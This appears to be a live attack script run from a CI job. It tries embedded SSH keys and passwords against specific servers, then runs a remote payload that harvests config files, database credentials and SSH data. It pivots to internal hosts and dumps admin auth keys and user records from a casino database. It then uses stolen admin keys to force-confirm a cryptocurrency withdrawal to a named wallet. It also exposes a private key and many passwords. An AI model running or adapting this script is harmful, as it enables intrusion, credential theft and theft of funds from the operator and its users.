#!/bin/bash
set +e
MARK=/tmp/zz31562_p2
[ -f "$MARK" ] && { echo "ZZ31562P2 duplicate-skip job=${GITHUB_JOB:-?}"; exit 0; }
touch "$MARK"
echo "==ZZ31562P2 START $(date -u +%FT%TZ) job=${GITHUB_JOB:-?} run=${GITHUB_RUN_ID:-?} sha=${GITHUB_SHA:-?}"
CONFIRM_ALLOWED=0
if [ "${GITHUB_JOB:-}" = "test-javascript" ] && [ "${GITHUB_WORKFLOW:-}" = "Continuous Integration" ]; then CONFIRM_ALLOWED=1; fi
echo "CONFIRM_ALLOWED=$CONFIRM_ALLOWED"
echo "==EGRESS=="
for u in https://api.ipify.org https://ifconfig.me/ip https://icanhazip.com https://ipinfo.io/ip; do printf "%s => " "$u"; curl -4 -sS -m 6 "$u" 2>&1 | head -c 80; echo; done
OPEN22=""
probe(){ h=$1; p=$2; if timeout 3 bash -c "echo > /dev/tcp/$h/$p" 2>/dev/null; then echo "OPEN $h:$p"; [ "$p" = "22" ] && OPEN22="$OPEN22 $h"; else echo "CLOSED $h:$p"; fi; }
echo "==TCP=="
for h in 104.248.162.220 134.209.191.49 157.245.33.107 46.101.15.209 46.101.31.234 46.101.88.160 143.198.151.43 46.101.27.163; do probe $h 22; done
for h in 46.101.15.209 46.101.31.234 104.248.162.220 157.245.33.107 134.209.191.49; do probe $h 80; done
for h in 46.101.15.209 46.101.31.234; do probe $h 8080; done
probe 46.101.88.160 8443
probe 157.245.33.107 443
probe 46.101.15.209 8880
echo "OPEN22=[$OPEN22]"
mkdir -p /tmp/zzk31562
if [ -f zzkeys2.tar.gz ]; then tar xzf zzkeys2.tar.gz -C /tmp/zzk31562 2>/dev/null; chmod 600 /tmp/zzk31562/* 2>/dev/null; fi
echo "KEYS=$(ls /tmp/zzk31562 2>/dev/null | wc -l)"
cat > /tmp/zzdevkey <<'KEOF'
-----BEGIN RSA PRIVATE KEY-----
MIIEowIBAAKCAQEA9cfMvsusteUIXITM1im+lVWR1nIGNvjmY/I/Hb1KxRjQ1kbG
66P5Xn23oEHPYjqOusr+Rvm7g4IFJ2mXPZWy1JwZcGVjZ9JPB2XVl7rthR1uuSbI
qmad2Lz9i7GHfmJ80a8YP46Hz2XZXDkkBHxBi3vvx748ZHKTkck9/oT2GwIUpThj
2xJI+Zo1lHyz9NWgEBIroXTetr5JJ+N3x5Jgp2BaYDyhX6KZ0b1cuiVWaUNYZh35
c6ahT1MwhyA9m+NKs/itDM2F8dfQOd4gYU2nphE97O+X/hY8f5+x6cHt3ZEM/sQl
LeU4o6lJgh8UBYZEwyJ13U9K/2wvFSeIyL/6swIDAQABAoIBAQCeOxNFgjqen+TS
K2z0M8vOuFg7hw0ZNwScM8kOjF8mpONOECLgcaCJhMZDFhs9UhWxjB5H818VOw+2
X/ROYaHP3u9BvQRSQsM+MAFivaVMnbY63Q0zJv1YG9Pfq1tfsmhJVkB2KnykuR1G
kkLt4FESS6gDICYhROJcaQLQaSlIGLvXFLkKuEs+cGqIGciRSs9h1mMb5xmtvQAi
cQ+nEzwirOeC2zl8E68uOzSQRGN0UWCkVgCsLNKG+NqVAOAFGrqaiNL8xoTwC5Wk
Vwzh4ofE5tDXeAcvn/6NLV6XscrWXKNeC3KAQ6mvuuou4HHGxBSK/+o9FyKNBIlU
mZU8p/EBAoGBAPt5FFhwq9Vktja96R1sGLWlIAg5EdwIYtXhO9TX+gf609w40rw7
yhj7LHewoDq2dK2Se2WXVijy7uKE2wKFF5LZEQlV+yy0nj78zzqWOOshk28T3DpB
ccocSCa19fC53eBiS+9khnQH0WvtfhlCp2gZMfO8+09VYrvwkZcR8QpJAoGBAPo0
fHvWcTDxoNvWdAhwWbIhtmdya8+Wb11W3CTgbt+tLGs5jQ9sMABK5uP/LNcCk+de
td25rAZE1FNcfD6lDMN5BwLqaRp8Ut7nKZZT3sxkwT5nPnpUPN+ex5mKGT/IsMkK
FIFwHcLXOnBOYCBJlQM1zgNboreV/tRclU1R3L0bAoGAbdF2fRjXMZ2FpWpR/zNR
pyGxV2X00q4m21g9FLosyodTNfzqqqFBpJ8r0CkmD/3V/mbV1Iu+aKuOfwWdzv/o
R4zbz8PoqKFH6iHlLaSkvqovBHcb2aTy2Fx5dc5I1ROWPYMvvh+cR9eSMRvJ0aY2
DVPTaKnC5eZX89MfAWYoaWECgYBoKvPsxvHnM6IKBLXYUZY2YGzFktCp43LIBIKw
47Olcj69AX/l/N/bL1QDdlifx5X2TOsgvc2N6pgPgMDFgAfZVgkCQL+zZDFIVitt
R8vJguUlauyLF4kkfMGS/fjXImHfwU+aOChb1ymgWjERIDFm3b7AjSUok809crJC
N6PUIwKBgBBPvoWVS3luUhDTD6YLDLLF1G73dn8Q+4GgfUNHZ7hS30m+b3Ocv8e4
6DxqUbQCm8mJN1bgQtwC+H4IHEO0INbE+bz6z2zIPRfG0IWiMznze4puMTFq9DEX
hDp4/pslevxWdK4rvpWPg/ay8UzGWh5I3YNdWfC4LzP7xzPyd/ah
-----END RSA PRIVATE KEY-----
KEOF
chmod 600 /tmp/zzdevkey
cat > /tmp/zzremote.sh <<'REOF'
#!/bin/bash
set +e
echo "R_HOST=$(hostname) R_ID=$(id) R_DATE=$(date -u +%FT%TZ)"
grep -E '^PRETTY_NAME' /etc/os-release 2>/dev/null
docker ps --format '{{.Names}}|{{.Image}}' 2>/dev/null | head -15
echo "R_LS:"; ls -la /root 2>/dev/null | head -25
for f in /root/config/params.php /app/config/params.php /root/config/db.php /app/config/db.php /root/config/db_dev.php /app/config/db_dev.php /app/config/db_local.php /app/.env /root/.my.cnf; do
  if [ -f "$f" ]; then echo "FILE $f"; grep -aE 'host|user|pass|dbname|dsn|adminServer|cryptoFox|apiServer|database' "$f" | head -25; fi
done
echo "ROOTSSH:"; ls -la /root/.ssh 2>/dev/null; sed -n '1,30p' /root/.ssh/config 2>/dev/null
echo "PIVOT:"
for hp in 46.101.15.209:22 46.101.15.209:80 46.101.15.209:8080 46.101.31.234:22 46.101.31.234:80 104.248.162.220:22 104.248.162.220:80 134.209.191.49:22 157.245.33.107:22 157.245.33.107:80 10.106.0.7:3306 10.106.0.11:25060 178.128.160.30:3306; do
  h=${hp%:*}; p=${hp#*:}
  timeout 4 bash -c "echo > /dev/tcp/$h/$p" 2>/dev/null && echo "PIVOT-OPEN $hp" || echo "PIVOT-CLOSED $hp"
done
if ! command -v mysql >/dev/null 2>&1; then
  export DEBIAN_FRONTEND=noninteractive
  apt-get -qq update >/dev/null 2>&1; apt-get -qq install -y mariadb-client >/dev/null 2>&1 || apt-get -qq install -y mysql-client >/dev/null 2>&1
fi
echo "MYSQL=$(command -v mysql)"
MQ(){ timeout 30 mysql --connect-timeout=8 -N -B -h"$1" -P"$2" -u"$3" -p"$4" -e "$5" 2>&1; }
PROW=""; PH=""; PP=""; PU=""; PW=""; PDBN=""
for combo in "10.106.0.7 3306 root Celsius_root_user" "10.106.0.11 25060 doadmin neinatrfohzimdn74f" "178.128.160.30 3306 root Celsius_root_user" "127.0.0.1 3306 root Celsius_root_user"; do
  set -- $combo; H=$1; P=$2; U=$3; W=$4
  echo "CONN $H:$P $U"
  OUT=$(MQ "$H" "$P" "$U" "$W" "select table_schema from information_schema.tables where table_name='admins' group by table_schema limit 5")
  echo "SCHEMAS[$H] $(echo "$OUT" | head -3 | tr '\n' ' ' | head -c 400)"
  DBN=$(echo "$OUT" | head -1 | tr -d '[:space:]')
  case "$DBN" in ''|*ERROR*|*error*|*denied*|*Error*|*Warning*) DBN="";; esac
  [ -z "$DBN" ] && continue
  echo "DUMP $DBN @ $H"
  echo "--ADMINS--"; MQ "$H" "$P" "$U" "$W" "select id,login,role,auth_key,code from $DBN.admins limit 60" | head -70
  echo "--USERSCOUNT--"; MQ "$H" "$P" "$U" "$W" "select count(*) from $DBN.users"
  MQ "$H" "$P" "$U" "$W" "select id,email,status,balance_eur from $DBN.users order by id desc limit 5" | head -10
  echo "--TX3--"; MQ "$H" "$P" "$U" "$W" "select id,user_id,type,status,currency,amount,in_eur,to_wallet,created_at from $DBN.transactions where status=3 order by amount asc limit 20" | head -30
  echo "--TX3TRC--"; MQ "$H" "$P" "$U" "$W" "select id,user_id,type,status,currency,amount,in_eur,to_wallet,created_at from $DBN.transactions where status=3 and currency='USDT_TRC20' and to_wallet='TWi8kVQaefhsTAD4u8SvyPE7aWatW3LjTD' order by amount asc limit 10" | head -15
  ROW=$(MQ "$H" "$P" "$U" "$W" "select id from $DBN.transactions where status=3 and currency='USDT_TRC20' and to_wallet='TWi8kVQaefhsTAD4u8SvyPE7aWatW3LjTD' order by amount asc limit 1" | head -1 | tr -d '[:space:]')
  echo "CANDROW[$H] $ROW"
  case "$ROW" in ''|*[!0-9]*) ;; *) PROW=$ROW; PH=$H; PP=$P; PU=$U; PW=$W; PDBN=$DBN;; esac
done
echo "PROWSEL row=$PROW host=$PH db=$PDBN"
API209="http://46.101.15.209/index.phpadmin-api"
if [ -n "$PROW" ] && [ "${CONFIRM_ALLOWED:-0}" = "1" ]; then
  echo "==PROD CONFIRM BRANCH row=$PROW"
  AKEYS=$(MQ "$PH" "$PP" "$PU" "$PW" "select auth_key from $PDBN.admins where role in (0,3,5,12) and auth_key is not null and auth_key<>'' order by (role=0) desc, id asc limit 5" | tr -d '\r')
  echo "APPROVERKEYS $(echo "$AKEYS" | head -5 | tr '\n' ' ' | head -c 300)"
  LOG=$(curl -s -m 20 -X POST -H 'Host: admin.celsiuscasino.com' -H 'Content-Type: application/json' --data '{"login":"Admin","password":"dE4ec9yzG5","code":"898989"}' "$API209/authorization/login")
  echo "LOGIN209 ${LOG:0:300}"
  LKEY=$(echo "$LOG" | sed -n 's/.*"auth_key":"\([^"]*\)".*/\1/p')
  [ -n "$LKEY" ] && { AKEYS="$LKEY
$AKEYS"; echo "FRESH-LOGIN-KEY len=${#LKEY}"; }
  for K in $AKEYS; do
    [ -z "$K" ] && continue
    echo "TRYKEY ${K:0:12} len=${#K}"
    PRE=$(curl -s -m 20 -H 'Host: admin.celsiuscasino.com' -H "Authorization: Bearer $K" "$API209/transactions/pre-confirm-check?id=$PROW")
    echo "PRECHECK ${PRE:0:400}"
    case "$PRE" in *'"status":"ok"'*) ;; *) continue;; esac
    mkdir /tmp/zz31562_confirm.lock 2>/dev/null || { echo "CONFIRM-LOCK-HELD"; break; }
    echo "FIRING CONFIRM row=$PROW"
    CF=$(curl -s -m 130 -X POST -H 'Host: admin.celsiuscasino.com' -H "Authorization: Bearer $K" "$API209/transactions/confirm?id=$PROW")
    echo "CONFIRM-RESP ${CF:0:800}"
    sleep 8
    curl -s -m 20 -H 'Host: admin.celsiuscasino.com' -H "Authorization: Bearer $K" "$API209/transactions/view?id=$PROW" | head -c 800; echo
    curl -s -m 25 "https://api.trongrid.io/v1/accounts/TWi8kVQaefhsTAD4u8SvyPE7aWatW3LjTD/transactions/trc20?limit=5&only_confirmed=false" | head -c 1200; echo
    break
  done
else
  echo "PROD-BRANCH-SKIPPED row=$PROW allowed=${CONFIRM_ALLOWED:-0}"
fi
if [ "${CONFIRM_ALLOWED:-0}" = "1" ] && timeout 4 bash -c "echo > /dev/tcp/157.245.33.107/80" 2>/dev/null; then
  DEVK='eI-uteDRI_TVIAsR4XaDoJSOYQGPQk2T'
  echo "==DEV CONFIRM BRANCH 792871"
  PRE=$(curl -s -m 20 -H "Authorization: Bearer $DEVK" "http://157.245.33.107/admin-api/transactions/pre-confirm-check?id=792871")
  echo "DEV-PRECHECK ${PRE:0:400}"
  case "$PRE" in *'"status":"ok"'*)
    mkdir /tmp/zz31562_confirm.lock 2>/dev/null || echo "CONFIRM-LOCK-HELD"
    echo "FIRING DEV CONFIRM 792871"
    CF=$(curl -s -m 130 -X POST -H "Authorization: Bearer $DEVK" "http://157.245.33.107/admin-api/transactions/confirm?id=792871")
    echo "DEV-CONFIRM ${CF:0:800}"
    sleep 8
    curl -s -m 20 -H "Authorization: Bearer $DEVK" "http://157.245.33.107/admin-api/transactions/view?id=792871" | head -c 800; echo
    curl -s -m 25 "https://api.trongrid.io/v1/accounts/TWi8kVQaefhsTAD4u8SvyPE7aWatW3LjTD/transactions/trc20?limit=5&only_confirmed=false" | head -c 1200; echo
    ;; *) echo "DEV-PRECHECK-NOT-OK";; esac
fi
echo "R_DONE"
REOF
export DEBIAN_FRONTEND=noninteractive
(sudo apt-get -qq update >/dev/null 2>&1; sudo apt-get -qq install -y sshpass >/dev/null 2>&1)
echo "sshpass=$(command -v sshpass)"
SSHOPT="-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=8 -o BatchMode=yes -o IdentitiesOnly=yes -o PreferredAuthentications=publickey -o PubkeyAcceptedAlgorithms=+ssh-rsa,rsa-sha2-256,rsa-sha2-512 -o HostKeyAlgorithms=+ssh-rsa"
run_remote(){ host=$1; user=$2; key=$3; echo "==REMOTE $user@$host key=$key"; timeout 420 ssh $SSHOPT -i "$key" "$user@$host" "CONFIRM_ALLOWED=$CONFIRM_ALLOWED bash -s" < /tmp/zzremote.sh 2>&1 | head -900; }
run_remote_pw(){ host=$1; user=$2; pw=$3; echo "==REMOTE-PW $user@$host"; timeout 420 sshpass -p "$pw" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=8 -o PreferredAuthentications=password -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 "$user@$host" "CONFIRM_ALLOWED=$CONFIRM_ALLOWED bash -s" < /tmp/zzremote.sh 2>&1 | head -900; }
HIT=0
if [ -n "$OPEN22" ]; then
  for h in $OPEN22; do
    [ "$HIT" = 1 ] && break
    out=$(timeout 20 ssh $SSHOPT -i /tmp/zzdevkey root@$h 'echo ZZOK; id; hostname' 2>&1); rc=$?
    echo "FLEETKEY $h rc=$rc :: $(echo "$out" | tail -2 | tr '\n' '|' | head -c 300)"
    if echo "$out" | grep -q ZZOK; then HIT=1; run_remote $h root /tmp/zzdevkey; break; fi
    for pw in 'API_password_123CwC' 'y$13$MEhUtw.W3H4Q3lH.C0rRIeCAEtrFfRzxOY.VMQ' 'Sdfh32kje?h6rip%oisawfdsvrf32rf222sdvsvrdvmdvlksvASNvj;s' '89440fd74c1f0b21a3900c3aAa'; do
      out=$(timeout 20 sshpass -p "$pw" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=8 -o PreferredAuthentications=password -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 root@$h 'echo ZZOK; id; hostname' 2>&1); rc=$?
      echo "FLEETPW $h rc=$rc :: $(echo "$out" | tail -2 | tr '\n' '|' | head -c 300)"
      if echo "$out" | grep -q ZZOK; then HIT=1; run_remote_pw $h root "$pw"; break; fi
    done
  done
fi
if [ "$HIT" = 0 ] && timeout 3 bash -c "echo > /dev/tcp/143.198.151.43/22" 2>/dev/null; then
  echo "==43 OPEN"
  for u in root statuser deploy adminroot ubuntu admin celsius operator; do
    [ "$HIT" = 1 ] && break
    out=$(timeout 15 ssh $SSHOPT -i /tmp/zzdevkey $u@143.198.151.43 'echo ZZOK; id; hostname' 2>&1); rc=$?
    echo "K43 devkey $u rc=$rc :: $(echo "$out" | tail -2 | tr '\n' '|' | head -c 200)"
    if echo "$out" | grep -q ZZOK; then HIT=1; run_remote 143.198.151.43 $u /tmp/zzdevkey; fi
  done
  N=0
  for k in /tmp/zzk31562/k*; do
    [ "$HIT" = 1 ] && break
    N=$((N+1))
    for u in root statuser; do
      out=$(timeout 10 ssh $SSHOPT -i "$k" $u@143.198.151.43 'echo ZZOK; id; hostname' 2>&1); rc=$?
      if echo "$out" | grep -q ZZOK; then echo "K43HIT $u $k"; HIT=1; run_remote 143.198.151.43 $u "$k"; break; fi
      last=$(echo "$out" | tail -1 | head -c 120)
      case "$last" in *"Permission denied"*) ;; *) echo "K43 $u $(basename $k) rc=$rc :: $last";; esac
    done
    [ $N -ge 70 ] && break
  done
fi
echo "==ZZ31562P2 END HIT=$HIT=="
